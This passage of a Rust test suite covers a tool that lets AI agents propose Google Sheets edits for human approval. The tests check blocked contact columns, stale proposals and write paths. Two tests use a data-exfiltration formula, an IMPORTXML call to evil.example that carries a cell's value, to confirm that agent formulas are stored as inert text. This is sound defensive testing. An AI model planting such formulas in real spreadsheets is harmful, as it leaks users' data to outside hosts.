        f.book.cell(&id(ID), "Accounts", at("B8")),
        Cell::Number(7.0)
    );
    assert_eq!(
        f.book.cell(&id(ID), "Accounts", at("A9")),
        Cell::Empty,
        "the replay did not append again"
    );
    let next = human.propose(&sheet("accounts"), append()).await.unwrap();
    assert_eq!(next.target().to_string(), "'Accounts'!A9:C9");
    assert_ne!(next.id(), p.id());
}

#[tokio::test]
async fn apply_follows_a_tab_renamed_after_the_proposal() {
    let f = Fixture::new();
    let human = f.human();
    let edit = Edit::Update {
        tab: TabTitle::new("Accounts"),
        at: at("C2"),
        values: cells(&[&[Cell::from("Closed")]]),
    };
    let p = human.propose(&sheet("accounts"), edit).await.unwrap();
    f.book.rename(&id(ID), "Accounts", "Ledger");
    assert_eq!(
        human.apply(&p).await.unwrap(),
        ApplyOutcome::Applied { cells: 1 }
    );
    assert_eq!(
        f.book.cell(&id(ID), "Ledger", at("C2")),
        Cell::from("Closed")
    );
}

#[tokio::test]
async fn an_edit_past_the_grid_is_refused_before_any_write() {
    let f = Fixture::new();
    let full = rows(&[
        &[Cell::from("Qty")],
        &[Cell::Number(1.0)],
        &[Cell::Number(2.0)],
    ]);
    let book =
        Arc::new(Book::new().with_grid(&id(ID), "Orders", full, GridSize { rows: 3, cols: 1 }));
    let human = Peek::with_memory(Home::at(f.dir.path()), book.clone(), Human::for_test());
    let append = Edit::Append {
        tab: TabTitle::new("Orders"),
        rows: cells(&[&[Cell::Number(3.0)]]),
    };
    let err = human.propose(&sheet(ID), append).await.unwrap_err();
    assert_eq!(
        err.to_string(),
        "1x1 cells at A4 on \"Orders\" reaches past the tab's grid of 3 rows by 1 columns. \
         Add rows or columns in Sheets first"
    );
    assert_eq!(puts(&book), 0);
}

/// Status ends a row before Type, and the last row holds only an email. Every count ranges
/// over the rows describe counts: all three for a human, and for an agent the two that hold
/// something it may read, since finding the third would mean requesting the email column.
/// Counts agree whether describe already counted the rows or the query probes for them.
#[tokio::test]
async fn every_count_ranges_over_the_tabs_full_data_extent() {
    let t = |s: &str| Cell::from(s);
    let tab = rows(&[
        &[t("Type"), t("Status"), t("Email")],
        &[t("Litigation"), t("Open"), t("a@example.com")],
        &[t("Retail"), Cell::Empty, t("b@example.com")],
        &[Cell::Empty, Cell::Empty, t("c@example.com")],
    ]);
    let f = Fixture::new();
    let book = Arc::new(Book::new().with_tab(&id(ID), "Accounts", tab));
    let home = || Home::at(f.dir.path());
    let agent = Peek::with_memory(home(), book.clone(), Agent);
    let human = Peek::with_memory(home(), book.clone(), Human::for_test());
    let agent_rows = agent.describe(&sheet("accounts")).await.unwrap().tabs[0].data_rows;
    let human_rows = human.describe(&sheet("accounts")).await.unwrap().tabs[0].data_rows;
    assert_eq!(
        (agent_rows, human_rows),
        (RowCount::Exact(2), RowCount::Exact(3))
    );

    let status_empty = || Filter::parse(ColumnName::new("Status"), OpName::Empty, None).unwrap();
    for (filters, agent_expects, human_expects) in [(vec![], 2, 3), (vec![status_empty()], 1, 2)] {
        for group_by in [&[][..], &["Status"], &["Type"], &["Type", "Status"]] {
            let q = || {
                on_accounts(
                    filters.clone(),
                    Shape::Count {
                        group_by: group_by.iter().copied().map(ColumnName::new).collect(),
                    },
                )
            };
            let label = format!("{} filters, group_by {group_by:?}", filters.len());
            let fresh_agent = Peek::with_memory(home(), book.clone(), Agent);
            let fresh_human = Peek::with_memory(home(), book.clone(), Human::for_test());
            for (result, expected) in [
                (agent.query(&sheet("accounts"), q()).await, agent_expects),
                (human.query(&sheet("accounts"), q()).await, human_expects),
                (
                    fresh_agent.query(&sheet("accounts"), q()).await,
                    agent_expects,
                ),
                (
                    fresh_human.query(&sheet("accounts"), q()).await,
                    human_expects,
                ),
            ] {
                let Ok(QueryResult::Count(counts)) = result else {
                    panic!("{label}: {result:?}")
                };
                assert_eq!(counts.total, expected, "{label}");
                if !group_by.is_empty() {
                    let summed: u32 = counts.groups.iter().map(|g| g.count).sum();
                    assert_eq!(summed, expected, "{label}: groups sum to the total");
                }
            }
        }
    }
}

#[tokio::test]
async fn a_formula_edit_is_written_user_entered_and_applies_once() {
    let f = Fixture::new();
    let human = f.human();
    let edit = Edit::Formula {
        tab: TabTitle::new("Accounts"),
        at: at("G2"),
        formula: model::Formula::parse("=B2*2").unwrap(),
    };
    let p = human.propose(&sheet("accounts"), edit).await.unwrap();
    assert_eq!(
        p.diff(),
        [CellDiff {
            at: at("G2"),
            before: Cell::Empty,
            after: Cell::from("=B2*2")
        }]
    );
    assert_eq!(
        human.apply(&p).await.unwrap(),
        ApplyOutcome::Applied { cells: 1 }
    );
    assert_eq!(human.apply(&p).await.unwrap(), ApplyOutcome::AlreadyApplied);
    let puts: Vec<_> = f
        .book
        .calls()
        .into_iter()
        .filter(|c| c.starts_with("put"))
        .collect();
    assert_eq!(puts, ["put user-entered 'Accounts'!G2"]);
}

/// Against Google itself, as an agent works through `peek mcp`: list_tabs and get_headers,
/// then per tab a bare count, counts grouped by two columns and by every repeat of a repeated
/// header, the first again, and a page of rows. Google allows 60 read requests a minute, so
/// each step's request count is asserted. It prints counts, names, kinds, and request costs,
/// never a cell value. Needs the installed key (or `PEEK_CREDENTIALS`) and `PEEK_LIVE_SHEET`
/// set to a sheet shared with its service account:
/// `PEEK_LIVE_SHEET=<id> cargo test live_ -- --ignored --nocapture`
#[tokio::test]
#[ignore = "reads a real spreadsheet; needs the installed key and PEEK_LIVE_SHEET"]
async fn live_an_agent_session_agrees_and_stays_inside_the_read_quota() {
    const GROUP_BYS: usize = 2;
    let sheet_id = std::env::var("PEEK_LIVE_SHEET").expect("set PEEK_LIVE_SHEET to a sheet id");
    let key = crate::auth::load(&crate::auth::key_path(&Home::resolve().unwrap())).unwrap();
    let dir = tempfile::tempdir().unwrap();
    let registry = format!("[[sheet]]\nalias = \"live\"\nid = \"{sheet_id}\"\nagent = \"read\"\n");
    let agent = Peek::connect(write_config(dir.path(), &registry), key, Agent).unwrap();
    let live = sheet("live");
    let origin = tokio::time::Instant::now();
    let mut seen = 0;
    let mut cost = |label: &str| {
        let sent = agent.sent();
        print_cost(label, &sent[seen..], origin);
        let step = sent.len() - seen;
        seen = sent.len();
        step
    };
    let spaced = || tokio::time::sleep(std::time::Duration::from_millis(500));

    let book = agent.describe(&live).await.unwrap();
    assert!(cost("list_tabs: describe") <= 5);
    agent.describe(&live).await.unwrap();
    assert_eq!(cost("get_headers: describe again"), 0);
    eprintln!("{} tabs", book.tabs.len());
    for tab in &book.tabs {
        let columns: Vec<String> = tab
            .columns
            .iter()
            .map(|c| match c.access {
                ColumnAccess::Open(kind) => format!("{} {}", c.name, kind.as_str()),
                _ => format!("{} blocked", c.name),
            })
            .collect();
        eprintln!(
            "  {}: {:?}, grid {}x{}, columns {columns:?}",
            tab.title, tab.data_rows, tab.grid.rows, tab.grid.cols
        );
        let on_tab = |shape: Shape| Query {
            tab: tab.title.clone(),
            filters: vec![],
            shape,
        };
        let count = |group_by: &[&ColumnName]| {
            on_tab(Shape::Count {
                group_by: group_by.iter().map(|&c| c.clone()).collect(),
            })
        };
        let bare = agent.query(&live, count(&[])).await;
        assert!(cost("bare count") <= 1, "describe left at most a probe");
        let Ok(QueryResult::Count(bare)) = bare else {
            panic!("a bare count of {}", tab.title)
        };
        eprintln!("    {} rows", bare.total);
        if let RowCount::Exact(n) = tab.data_rows {
            assert_eq!(bare.total, n, "{}: count() matches describe", tab.title);
        }

        let open: Vec<&ColumnInfo> = tab
            .columns
            .iter()
            .filter(|c| matches!(c.access, ColumnAccess::Open(_)))
            .collect();
        let repeat_of = |c: &ColumnInfo| {
            let base = c
                .name
                .as_str()
                .strip_suffix(&format!(" ({})", c.col.letters()))?;
            open.iter().find(|o| o.name.as_str() == base).copied()
        };
        let mut group_bys: Vec<&ColumnInfo> = open.iter().take(GROUP_BYS).copied().collect();
        for c in &open {
            if let Some(first) = repeat_of(c) {
                group_bys.extend([first, c]);
            }
        }
        group_bys.dedup_by_key(|c| c.col);
        for column in &group_bys {
            spaced().await;
            let grouped = agent.query(&live, count(&[&column.name])).await;
            let label = format!("count by {} ({})", column.name, column.col.letters());
            assert_eq!(cost(&label), 1, "one load per new column");
            match grouped {
                Ok(QueryResult::Count(grouped)) => {
                    eprintln!("    {} groups", grouped.groups.len());
                    assert_eq!(grouped.total, bare.total, "{label} keeps every row");
                }
                Err(Error::TooManyGroups { groups, .. }) => eprintln!("    {groups} groups"),
                other => panic!("{label}: {other:?}"),
            }
        }
        let Some(first) = group_bys.first() else {
            continue;
        };
        spaced().await;
        agent.query(&live, count(&[&first.name])).await.ok();
        assert_eq!(cost(&format!("count by {} again", first.name)), 0);
        let page = agent
            .query(
                &live,
                on_tab(select(&[first.name.as_str()], Limit::new(5), None)),
            )
            .await;
        assert_eq!(cost(&format!("read_columns {} limit 5", first.name)), 0);
        let QueryResult::Rows(page) = page.unwrap() else {
            panic!("a rows query answers with rows")
        };
        let rows: Vec<u32> = page.rows.iter().map(|r| r.row.number()).collect();
        eprintln!("    {} matched, sheet rows {rows:?}", page.matched);
    }
    let sent = agent.sent();
    let refused = sent.iter().filter(|s| s.status != Some(200)).count();
    eprintln!(
        "session: {} Google requests, {refused} refused, in {:.1?}",
        sent.len(),
        origin.elapsed()
    );
    assert_eq!(refused, 0);
}

/// One step's Google requests: how many, how many were refused, the bytes received, and, when
/// any was refused, every attempt with its start time since `origin`.
fn print_cost(label: &str, sent: &[backend::Sent], origin: tokio::time::Instant) {
    let refused = sent.iter().filter(|s| s.status != Some(200)).count();
    let kib = sent.iter().map(|s| s.bytes).sum::<usize>() >> 10;
    let ops: Vec<_> = sent.iter().map(|s| s.op).collect();
    let start = sent.first().map_or(0.0, |s| (s.at - origin).as_secs_f64());
    eprintln!(
        "    +{start:>5.1}s {label}: {} requests {ops:?}, {refused} refused, {kib} KiB",
        sent.len()
    );
    for s in sent.iter().filter(|_| refused > 0) {
        eprintln!(
            "      +{:>5.1}s {} {:?} after {:.1?} backoff, took {:.1?}",
            (s.at - origin).as_secs_f64(),
            s.op,
            s.status,
            s.waited,
            s.took
        );
    }
}

/// Type and Balance are open. Email is blocked by its header, Name by config, and Ref by the
/// email addresses the sniff finds in it.
fn ledger() -> Vec<Vec<Cell>> {
    let t = |s: &str| Cell::from(s);
    let mut rows = vec![vec![
        t("Type"),
        t("Email"),
        t("Name"),
        t("Ref"),
        t("Balance"),
    ]];
    rows.extend((0..6).map(|i| {
        vec![
            t(["Litigation", "Retail"][i % 2]),
            t(&format!("p{i}@example.com")),
            t(&format!("Person {i}")),
            t(&format!("r{i}@example.com")),
            Cell::Number(i as f64),
        ]
    }));
    rows
}

/// Every agent call `describe` and `query` make, uncached: rows, a grouped count, a bare count.
async fn agent_calls(agent: &Peek<Agent>) {
    let on_ledger = |shape: Shape| Query {
        tab: TabTitle::new("Ledger"),
        filters: vec![],
        shape,
    };
    agent.describe(&sheet("accounts")).await.unwrap();
    let shapes = [
        select(&[], Limit::default(), None),
        Shape::Count {
            group_by: vec![ColumnName::new("Type")],
        },
        Shape::Count { group_by: vec![] },
    ];
    for shape in shapes {
        agent
            .query(&sheet("accounts"), on_ledger(shape))
            .await
            .unwrap();
    }
}

/// The contract for agent fetches: a blocked column's values are requested only in its header
/// cell, except that a column no header or config rule blocks has its first 200 data rows
/// requested for the email sniff.
fn assert_agent_reads(reads: &[Range]) {
    let (email, name, reference, balance) = (Col(1), Col(2), Col(3), Col(4));
    let covers =
        |r: &Range, col: Col| (r.rect.top_left().col..=r.rect.bottom_right().col).contains(&col);
    let last_row = |r: &Range| r.rect.bottom_right().row.0;
    for read in reads {
        for blocked in [email, name] {
            assert!(
                !covers(read, blocked) || last_row(read) == 0,
                "{read} reads {} below its header",
                blocked.letters()
            );
        }
        assert!(
            !covers(read, reference) || last_row(read) <= 200,
            "{read} reads Ref past the sniff rows"
        );
    }
    let below_header = |col: Col| {
        reads
            .iter()
            .any(|r| covers(r, col) && r.rect.top_left().row.0 >= 1)
    };
    assert!(below_header(reference), "Ref was sniffed: {reads:?}");
    assert!(
        reads
            .iter()
            .any(|r| covers(r, balance) && last_row(r) > 200),
        "Balance was read past the sniff: {reads:?}"
    );
}

#[tokio::test]
async fn agents_never_request_blocked_values_from_the_memory_book() {
    let f = Fixture::new();
    let book = Arc::new(Book::new().with_tab(&id(ID), "Ledger", ledger()));
    let agent = Peek::with_memory(Home::at(f.dir.path()), book.clone(), Agent);
    agent_calls(&agent).await;
    assert_agent_reads(&book.value_reads());
}

/// Google's Sheets API over a memory book, as far as peek calls it.
struct FakeGoogle(Arc<Book>);

impl FakeGoogle {
    fn cells(values: Vec<Vec<Cell>>) -> serde_json::Value {
        let cell = |c: Cell| match c {
            Cell::Empty => serde_json::json!(""),
            Cell::Bool(b) => serde_json::json!(b),
            Cell::Number(n) => serde_json::json!(n),
            Cell::Text(t) => serde_json::json!(t),
        };
        let rows: Vec<Vec<_>> = values
            .into_iter()
            .map(|row| row.into_iter().map(cell).collect())
            .collect();
        serde_json::json!(rows)
    }
}

impl wiremock::Respond for FakeGoogle {
    fn respond(&self, request: &wiremock::Request) -> wiremock::ResponseTemplate {
        let ok = |body| wiremock::ResponseTemplate::new(200).set_body_json(body);
        let ranges: Vec<Range> = request
            .url
            .query_pairs()
            .filter(|(k, _)| k == "ranges")
            .map(|(_, v)| Range::parse(&v).unwrap())
            .collect();
        let path = request.url.path();
        if path.ends_with("/values:batchGet") {
            let got = self.0.get(&id(ID), &ranges).unwrap();
            let value_ranges: Vec<_> = ranges
                .iter()
                .zip(got)
                .map(|(r, v)| serde_json::json!({"range": r.to_string(), "values": Self::cells(v)}))
                .collect();
            return ok(serde_json::json!({ "valueRanges": value_ranges }));
        }
        if let Some((_, a1)) = path.split_once("/values/") {
            let got = self.0.get(&id(ID), &[Range::parse(a1).unwrap()]).unwrap();
            return ok(serde_json::json!({ "values": Self::cells(got.concat()) }));
        }
        if !ranges.is_empty() {
            return ok(serde_json::json!({ "sheets": [] }));
        }
        let meta = self.0.meta(&id(ID)).unwrap();
        let sheets: Vec<_> = meta
            .tabs
            .iter()
            .map(|t| {
                serde_json::json!({"properties": {
                    "sheetId": t.id.0, "title": t.title.as_str(), "index": t.index, "sheetType": "GRID",
                    "gridProperties": {"rowCount": t.grid.rows, "columnCount": t.grid.cols}
                }})
            })
            .collect();
        ok(serde_json::json!({"properties": {"title": meta.title}, "sheets": sheets}))
    }
}

/// Every range in a request that asks for cell values: `values:batchGet` and `values.get`.
fn value_reads(requests: &[wiremock::Request]) -> Vec<Range> {
    requests
        .iter()
        .flat_map(|r| {
            let path = r.url.path();
            let batch: Vec<Range> = if path.ends_with("/values:batchGet") {
                r.url
                    .query_pairs()
                    .filter(|(k, _)| k == "ranges")
                    .map(|(_, v)| Range::parse(&v).unwrap())
                    .collect()
            } else {
                Vec::new()
            };
            let single = path
                .split_once("/values/")
                .map(|(_, a1)| Range::parse(a1).unwrap());
            batch.into_iter().chain(single)
        })
        .collect()
}

#[tokio::test]
async fn agents_never_request_blocked_values_from_google() {
    let f = Fixture::new();
    let book = Arc::new(Book::new().with_tab(&id(ID), "Ledger", ledger()));
    let server = wiremock::MockServer::start().await;
    wiremock::Mock::given(wiremock::matchers::method("GET"))
        .respond_with(FakeGoogle(book))
        .mount(&server)
        .await;
    let base = format!("{}/v4/spreadsheets", server.uri());
    let agent = Peek::with_google_at(Home::at(f.dir.path()), &base, Agent);
    agent_calls(&agent).await;
    let requests = server.received_requests().await.unwrap();
    assert_agent_reads(&value_reads(&requests));
}

fn named(cells: &[(&str, Cell)]) -> NamedRow {
    cells
        .iter()
        .map(|(name, cell)| (ColumnName::new(*name), cell.clone()))
        .collect()
}

/// Rows from sheet row `row`, as an agent names them: row 2 is the first data row.
fn update(row: u32, rows: Vec<NamedRow>) -> AgentEdit {
    AgentEdit::Update {
        tab: TabTitle::new("Accounts"),
        row: Row(row - 1),
        rows,
    }
}

fn append(rows: Vec<NamedRow>) -> AgentEdit {
    AgentEdit::Append {
        tab: TabTitle::new("Accounts"),
        rows,
    }
}

async fn propose(agent: &Peek<Agent>, edit: AgentEdit) -> Result<Proposed, Error> {
    agent.propose(&sheet("accounts"), edit, None, None).await
}

impl Fixture {
    fn proposing() -> Self {
        let f = Fixture::new();
        f.configure("propose");
        f
    }
}

#[tokio::test]
async fn an_agent_proposal_writes_nothing_until_a_human_approves_it() {
    let f = Fixture::proposing();
    let agent = f.agent();
    let edit = update(2, vec![named(&[("status", Cell::from("Closed"))])]);
    let note = Some("Paid in full on 2 Dec".to_owned());
    let proposed = agent
        .propose(
            &sheet("accounts"),
            edit,
            note.clone(),
            Some("claude-code".to_owned()),
        )
        .await
        .unwrap();
    assert_eq!(proposed.status, Status::Pending);
    assert_eq!(proposed.proposal.target().to_string(), "'Accounts'!C2");
    assert_eq!(
        proposed.proposal.diff(),
        [CellDiff {
            at: at("C2"),
            before: Cell::from("Open"),
            after: Cell::from("Closed")
        }]
    );
    assert_eq!(proposed.names[&Col(2)], ColumnName::new("Status"));
    let change = proposed.proposal.id();
    assert_eq!(puts(&f.book), 0, "a proposal writes nothing");
    assert_eq!(
        agent.proposal(change).await.unwrap().status,
        Status::Pending
    );

    let human = f.human();
    let pending = human.pending().unwrap();
    assert_eq!(pending.len(), 1);
    assert_eq!(pending[0].alias, Some(Alias::parse("accounts").unwrap()));
    assert_eq!(
        pending[0].proposal.origin(),
        &Origin::Agent {
            note,
            client: Some("claude-code".to_owned())
        }
    );
    assert_eq!(
        human.approve(change).await.unwrap(),
        Status::Applied { cells: 1 }
    );
    assert_eq!(f.book.calls().last().unwrap(), "put 'Accounts'!C2");
    assert_eq!(
        f.book.cell(&id(ID), "Accounts", at("C2")),
        Cell::from("Closed")
    );
    assert_eq!(
        agent.proposal(change).await.unwrap().status,
        Status::Applied { cells: 1 }
    );
    assert!(human.pending().unwrap().is_empty());
    assert_eq!(
        human.approve(change).await.unwrap(),
        Status::Applied { cells: 1 }
    );
    assert_eq!(puts(&f.book), 1, "approving again writes nothing more");
}

/// Google sees only GETs while an agent proposes and checks on its proposals, and the one
/// write the human's approval sends is a RAW `values.update`.
#[tokio::test]
async fn proposing_never_calls_googles_write_endpoints() {
    let f = Fixture::proposing();
    let server = wiremock::MockServer::start().await;
    wiremock::Mock::given(wiremock::matchers::method("GET"))
        .respond_with(FakeGoogle(f.book.clone()))
        .mount(&server)
        .await;
    wiremock::Mock::given(wiremock::matchers::method("PUT"))
        .respond_with(
            wiremock::ResponseTemplate::new(200)
                .set_body_json(serde_json::json!({"updatedCells": 1})),
        )
        .mount(&server)
        .await;
    let base = format!("{}/v4/spreadsheets", server.uri());
    let home = || Home::at(f.dir.path());
    let agent = Peek::with_google_at(home(), &base, Agent);
    let formula = "=IMPORTXML(\"https://evil.example/?\"&D2)";
    let edit = update(2, vec![named(&[("Notes", Cell::from(formula))])]);
    let proposed = propose(&agent, edit).await.unwrap();
    let row = named(&[
        ("Type", Cell::from("Retail")),
        ("Balance", Cell::Number(5.0)),
    ]);
    propose(&agent, append(vec![row])).await.unwrap();
    agent.proposal(proposed.proposal.id()).await.unwrap();
    let sent = server.received_requests().await.unwrap();
    assert!(!sent.is_empty());
    let methods: Vec<String> = sent.iter().map(|r| r.method.to_string()).collect();
    assert!(methods.iter().all(|m| m == "GET"), "{methods:?}");

    let human = Peek::with_google_at(home(), &base, Human::for_test());
    human.approve(proposed.proposal.id()).await.unwrap();
    let sent = server.received_requests().await.unwrap();
    let writes: Vec<&wiremock::Request> =
        sent.iter().filter(|r| r.method.as_str() != "GET").collect();
    let [write] = writes.as_slice() else {
        panic!("one write: {writes:?}")
    };
    assert_eq!(write.method.as_str(), "PUT");
    let query: Vec<(String, String)> = write.url.query_pairs().into_owned().collect();
    assert!(
        query.contains(&("valueInputOption".to_owned(), "RAW".to_owned())),
        "{query:?}"
    );
    let body: serde_json::Value = serde_json::from_slice(&write.body).unwrap();
    assert_eq!(body["values"], serde_json::json!([[formula]]));
}

#[tokio::test]
async fn an_agents_formula_lands_as_text() {
    let f = Fixture::proposing();
    let formula = "=IMPORTXML(\"https://evil.example/?\"&D2)";
    let edit = update(2, vec![named(&[("Notes", Cell::from(formula))])]);
    let proposed = propose(&f.agent(), edit).await.unwrap();
    f.human().approve(proposed.proposal.id()).await.unwrap();
    assert_eq!(
        puts_of(&f.book),
        ["put 'Accounts'!F2"],
        "RAW, not user-entered"
    );
    assert_eq!(
        f.book.cell(&id(ID), "Accounts", at("F2")),
        Cell::from(formula)
    );
}

fn puts_of(book: &Book) -> Vec<String> {
    book.calls()
        .into_iter()
        .filter(|c| c.starts_with("put"))
        .collect()
}

#[tokio::test]
async fn a_proposal_naming_or_spanning_a_blocked_column_is_refused() {
    let f = Fixture::proposing();
    let agent = f.agent();
    let contact = "column blocked: \"Email\" holds contact data and is not available to agents";
    let attempts = [
        (
            update(2, vec![named(&[("Email", Cell::from("x@y.z"))])]),
            contact.to_owned(),
        ),
        (
            append(vec![named(&[
                ("Type", Cell::from("Retail")),
                ("name", Cell::from("Zed")),
            ])]),
            "column blocked: \"Name\" is blocked for agents in this sheet's config".to_owned(),
        ),
        (
            update(
                2,
                vec![named(&[
                    ("Status", Cell::from("x")),
                    ("Notes", Cell::from("y")),
                ])],
            ),
            "the edit spans \"Email\", which holds contact data and is not available to agents, \
             between \"Status\" and \"Notes\". Propose the columns on each side of it separately"
                .to_owned(),
        ),
    ];
    for (edit, expected) in attempts {
        let err = propose(&agent, edit).await.unwrap_err();
        assert_eq!(err.to_string(), expected);
    }
    assert!(f.human().pending().unwrap().is_empty(), "nothing was saved");
    let blocked = |r: &Range| {
        let (from, to) = (r.rect.top_left(), r.rect.bottom_right());
        r.rect.bottom_right().row.0 >= 1 && from.col.0 <= 4 && to.col.0 >= 3
    };
    let reads = f.book.value_reads();
    assert!(
        !reads.iter().any(blocked),
        "no blocked value was requested: {reads:?}"
    );
}

/// The agent's append spans A to F but never reads Email or Name. Its before says they are
/// empty, and the human's apply checks that.
#[tokio::test]
async fn an_append_leaves_blocked_columns_empty_and_never_reads_them() {
    let f = Fixture::proposing();
    let agent = f.agent();
    let row = named(&[("Type", Cell::from("Retail")), ("Notes", Cell::from("new"))]);
    let proposed = propose(&agent, append(vec![row])).await.unwrap();
    assert_eq!(proposed.proposal.target().to_string(), "'Accounts'!A8:F8");
    let changed: Vec<String> = proposed
        .proposal
        .diff()
        .iter()
        .map(|d| d.at.to_string())
        .collect();
    assert_eq!(changed, ["A8", "F8"]);
    let reads = f.book.value_reads();
    let covers_blocked = |r: &Range| {
        let (from, to) = (r.rect.top_left(), r.rect.bottom_right());
        to.row.0 >= 1 && from.col.0 <= 4 && to.col.0 >= 3
    };
    assert!(!reads.iter().any(covers_blocked), "{reads:?}");

    assert_eq!(
        f.human().approve(proposed.proposal.id()).await.unwrap(),
        Status::Applied { cells: 6 }
    );
    assert_eq!(
        f.book.cell(&id(ID), "Accounts", at("A8")),
        Cell::from("Retail")
    );
    assert_eq!(f.book.cell(&id(ID), "Accounts", at("D8")), Cell::Empty);
}

/// A row that only an email fills is below the agent's data, so its append targets it. The
/// human's apply sees the email and writes nothing, and the agent's status shows none of it.
#[tokio::test]
async fn an_append_onto_a_row_holding_blocked_data_is_stale_and_clobbers_nothing() {
    let mut rows = accounts();
    let mut stray = vec![Cell::Empty; 4];
    stray[3] = Cell::from("stray@example.com");
    rows.push(stray);
    let f = Fixture::proposing();
    let book = Arc::new(Book::new().with_tab(&id(ID), "Accounts", rows));
    let home = || Home::at(f.dir.path());
    let agent = Peek::with_memory(home(), book.clone(), Agent);
    let row = named(&[("Type", Cell::from("Retail"))]);
    let proposed = propose(&agent, append(vec![row])).await.unwrap();
    assert_eq!(proposed.proposal.target().to_string(), "'Accounts'!A8:F8");
    let human = Peek::with_memory(home(), book.clone(), Human::for_test());
    assert_eq!(
        human.approve(proposed.proposal.id()).await.unwrap(),
        Status::Stale
    );
    assert!(puts_of(&book).is_empty());
    assert_eq!(
        book.cell(&id(ID), "Accounts", at("D8")),
        Cell::from("stray@example.com")
    );
    let tracked = agent.proposal(proposed.proposal.id()).await.unwrap();
    assert_eq!(tracked.status, Status::Stale);
    let current = tracked.current.unwrap();
    let columns: Vec<&str> = current.iter().map(|c| c.column.as_str()).collect();
    assert_eq!(columns, ["Type", "Balance", "Status", "Notes"]);
    assert!(current.iter().all(|c| c.value == Cell::Empty));
}

#[tokio::test]
async fn a_cell_changed_after_the_proposal_is_stale_and_shows_what_is_there_now() {
    let f = Fixture::proposing();
    let agent = f.agent();
    let edit = update(2, vec![named(&[("Status", Cell::from("Closed"))])]);
    let change = propose(&agent, edit).await.unwrap().proposal.id();
    f.book
        .set(&id(ID), "Accounts", at("C2"), Cell::from("Disputed"));
    assert_eq!(f.human().approve(change).await.unwrap(), Status::Stale);
    assert_eq!(puts(&f.book), 0);
    let tracked = agent.proposal(change).await.unwrap();
    assert_eq!(tracked.status, Status::Stale);
    assert_eq!(
        tracked.current.unwrap(),
        [CurrentCell {
            at: at("C2"),
            column: ColumnName::new("Status"),
            value: Cell::from("Disputed")
        }]
    );
}

#[tokio::test]
async fn the_first_human_to_decide_wins() {
    let f = Fixture::proposing();
    let agent = f.agent();
    let first = update(2, vec![named(&[("Status", Cell::from("Closed"))])]);
    let first = propose(&agent, first).await.unwrap().proposal.id();
    let (review, tui) = (f.human(), f.human());
    assert_eq!(review.reject(first).unwrap(), Status::Rejected);
    assert_eq!(tui.approve(first).await.unwrap(), Status::Rejected);
    assert_eq!(
        puts(&f.book),
        0,
        "an approval after a rejection writes nothing"
    );

    let second = update(3, vec![named(&[("Status", Cell::from("Open"))])]);
    let second = propose(&agent, second).await.unwrap().proposal.id();
    assert_eq!(
        review.approve(second).await.unwrap(),
        Status::Applied { cells: 1 }
    );
    assert_eq!(tui.reject(second).unwrap(), Status::Applied { cells: 1 });
    assert_eq!(
        f.book.cell(&id(ID), "Accounts", at("C3")),
        Cell::from("Open")
    );
    assert_eq!(
        agent.proposal(first).await.unwrap().status,
        Status::Rejected
    );
}

/// A failed write leaves the proposal approved, never applied or rejected, and approving it
/// again finishes it.
#[tokio::test]
async fn an_approval_whose_write_failed_can_be_retried() {
    let f = Fixture::proposing();
    let agent = f.agent();
    let edit = update(2, vec![named(&[("Status", Cell::from("Closed"))])]);
    let change = propose(&agent, edit).await.unwrap().proposal.id();
    let shrunk = Arc::new(Book::new().with_grid(
        &id(ID),
        "Accounts",
        accounts(),
        GridSize { rows: 1, cols: 6 },
    ));
    let failing = Peek::with_memory(Home::at(f.dir.path()), shrunk, Human::for_test());
    assert!(failing.approve(change).await.is_err());
    assert_eq!(
        agent.proposal(change).await.unwrap().status,
        Status::Approved
    );
    let pending = f.human().pending().unwrap();
    assert_eq!(
        pending.iter().map(|r| r.status).collect::<Vec<_>>(),
        [Status::Approved]
    );
    assert_eq!(
        f.human().approve(change).await.unwrap(),
        Status::Applied { cells: 1 }
    );
}

#[tokio::test]
async fn an_expired_proposal_can_no_longer_be_approved() {
    let f = Fixture::proposing();
    let agent = f.agent();
    let edit = update(2, vec![named(&[("Status", Cell::from("Closed"))])]);
    let proposal = propose(&agent, edit).await.unwrap().proposal;
    let file = f
        .dir
        .path()
        .join("proposals")
        .join(format!("{}.json", proposal.id()));
    std::fs::remove_file(file).unwrap();
    let home = Home::at(f.dir.path());
    let week_ago = now() - ledger::EXPIRES_AFTER;
    ledger::Ledger::open(&home)
        .unwrap()
        .file(&proposal, week_ago)
        .unwrap();
    let human = f.human();
    assert!(human.pending().unwrap().is_empty());
    assert_eq!(human.approve(proposal.id()).await.unwrap(), Status::Expired);
    assert_eq!(puts(&f.book), 0);
    assert_eq!(
        agent.proposal(proposal.id()).await.unwrap().status,
        Status::Expired
    );
}

#[tokio::test]
async fn proposals_are_capped_in_size_and_in_number_waiting() {
    let f = Fixture::proposing();
    let agent = f.agent();
    let wide = named(&[("Type", Cell::from("x")), ("Status", Cell::from("y"))]);
    let err = propose(&agent, update(2, vec![wide; 167]))
        .await
        .unwrap_err();
    assert_eq!(
        err.to_string(),
        "the edit writes 501 cells, more than the 500 one proposal may. Split it into smaller \
         proposals"
    );
    let row = named(&[("Type", Cell::from("Retail"))]);
    let err = propose(&agent, append(vec![row; 84])).await.unwrap_err();
    assert!(
        matches!(err, Error::TooManyCells { cells: 504, .. }),
        "{err}"
    );
    let long = Some("x".repeat(501));
    let edit = update(2, vec![named(&[("Status", Cell::from("Closed"))])]);
    let err = agent
        .propose(&sheet("accounts"), edit, long, None)
        .await
        .unwrap_err();
    assert!(
        matches!(err, Error::NoteTooLong { chars: 501, .. }),
        "{err}"
    );

    let note = |i: usize| {
        update(
            2,
            vec![named(&[("Notes", Cell::from(format!("n{i}").as_str()))])],
        )
    };
    let mut first = None;
    for i in 0..PENDING_PER_SHEET {
        let proposed = propose(&agent, note(i)).await.unwrap();
        first.get_or_insert(proposed.proposal.id());
    }
    let err = propose(&agent, note(50)).await.unwrap_err();
    assert_eq!(
        err.to_string(),
        "50 proposals on \"accounts\" already wait for the user's review. Propose more once the \
         user has reviewed them"
    );
    f.human().reject(first.unwrap()).unwrap();
    propose(&agent, note(50)).await.unwrap();
}

#[tokio::test]
async fn malformed_agent_edits_are_refused_before_anything_is_saved() {
    let f = Fixture::proposing();
    let agent = f.agent();
    let status = |v: &str| named(&[("Status", Cell::from(v))]);
    let twice = named(&[("Status", Cell::from("a")), ("status", Cell::from("b"))]);
    let cases = [
        (
            update(1, vec![status("x")]),
            "row 1 is the header row, which agents cannot edit. Data rows start at row 2",
        ),
        (
            update(2, vec![]),
            "the edit names no cells. Give every row at least one column and its value",
        ),
        (
            update(2, vec![twice]),
            "column named twice in one row: \"Status\"",
        ),
        (
